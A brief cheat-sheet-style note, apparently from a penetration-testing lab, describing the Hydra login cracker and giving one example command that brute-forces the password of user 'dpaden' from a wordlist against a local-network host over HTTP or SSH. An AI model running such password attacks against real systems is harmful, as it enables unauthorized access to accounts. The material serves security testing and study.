### [Hydra](https://tools.kali.org/password-attacks/hydra) is a parallelized login cracker which supports numerous protocols to attack. It is very fast and flexible, and new modules are easy to add. This tool makes it possible for researchers and security consultants to show how easy it would be to gain unauthorized access to a system remotely
***
### Syntax:
hydra -l dpaden -P demangled.txt http-get://192.168.4.246
* -l dpaden = login as user dpaden
* -P demangled.txt = use demangled.txt as password list
* http-get:// = use web to access target site
* ssh:// = ssh the target
